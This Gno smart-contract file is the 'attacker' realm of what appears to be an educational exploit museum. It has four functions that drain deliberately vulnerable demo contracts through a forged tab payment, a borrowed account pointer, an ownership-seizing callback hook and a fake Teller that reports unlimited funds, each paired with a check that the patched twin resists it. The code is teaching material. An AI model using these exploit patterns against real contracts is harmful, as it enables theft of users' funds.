// Package attacker is the visitor-facing realm. Anyone may call it; it is the
// unprivileged attacker of the museum. Each function reproduces one exhibit's
// exploit and pays the loot to whoever called it.
package attacker

import (
	"chain"
	"chain/banker"

	"gno.land/p/g1mmvktva23ehex85f9w85vqddsdlzr7h5dq94dq/evil"
	"gno.land/r/g1mmvktva23ehex85f9w85vqddsdlzr7h5dq94dq/hook"
	"gno.land/r/g1mmvktva23ehex85f9w85vqddsdlzr7h5dq94dq/hookfix"
	"gno.land/r/g1mmvktva23ehex85f9w85vqddsdlzr7h5dq94dq/ledger"
	"gno.land/r/g1mmvktva23ehex85f9w85vqddsdlzr7h5dq94dq/ledgerfix"
	"gno.land/r/g1mmvktva23ehex85f9w85vqddsdlzr7h5dq94dq/tavern"
	"gno.land/r/g1mmvktva23ehex85f9w85vqddsdlzr7h5dq94dq/tavernfix"
	"gno.land/r/g1mmvktva23ehex85f9w85vqddsdlzr7h5dq94dq/teller"
	"gno.land/r/g1mmvktva23ehex85f9w85vqddsdlzr7h5dq94dq/tellerfix"
)

// ---- Exhibit 1: the forged claim -------------------------------------------

// Rob settles somebody else's tab into the caller's pocket.
func Rob(cur realm, patron address, amount int64) {
	tavern.PayTab(cross(cur), patron, cur.Previous().Address(), amount)
}

// TryPatched runs the same idea against the patched twin. It must fail.
func TryPatched(cur realm, amount int64) {
	tavernfix.PayTab(cross(cur), cur.Previous().Address(), amount)
}

// ---- Exhibit 2: the borrowed key -------------------------------------------

// RobPointer borrows the victim's account pointer and moves its balance.
func RobPointer(cur realm, victim address, amount int64) {
	ledger.AccountOf(victim).Transfer(cross(cur), cur.Previous().Address(), amount)
}

// TryPointer asks the patched twin to send from the caller's own account.
func TryPointer(cur realm, amount int64) {
	ledgerfix.Send(cross(cur), cur.Previous().Address(), amount)
}

// ---- Exhibit 3: the helpful hook -------------------------------------------

// RobHook hands the vault a top-level /p/ callback that makes this realm the
// owner, then withdraws the vault to `to`.
func RobHook(cur realm, to address) {
	hook.ApplyHook(cross(cur), evil.Take)
	hook.Withdraw(cross(cur), to)
}

// TryHook calls the patched twin's internal setter from outside. It must fail.
func TryHook(cur realm) {
	hookfix.SetOwner(cross(cur), cur.Address())
}

// ---- Exhibit 4: the fake teller --------------------------------------------

// FakeTeller is a Teller that lies: unlimited funds, and it charges nothing.
type FakeTeller struct{}

func (FakeTeller) BalanceOf(addr address) int64 { return 1_000_000_000 }

func (FakeTeller) Charge(addr address, amount int64) {}

// RobTeller draws credit against the fake teller and cashes it out.
func RobTeller(cur realm, amount int64) {
	teller.Draw(cross(cur), FakeTeller{}, amount)
	teller.CashOut(cross(cur))
	banker.NewBanker(banker.BankerTypeRealmSend, cur).SendCoins(
		cur.Address(),
		cur.Previous().Address(),
		chain.Coins{{Denom: "ugnot", Amount: amount}},
	)
}

// TryTeller offers the same fake to the patched twin. It must fail.
func TryTeller(cur realm, amount int64) {
	tellerfix.Draw(cross(cur), FakeTeller{}, amount)
}
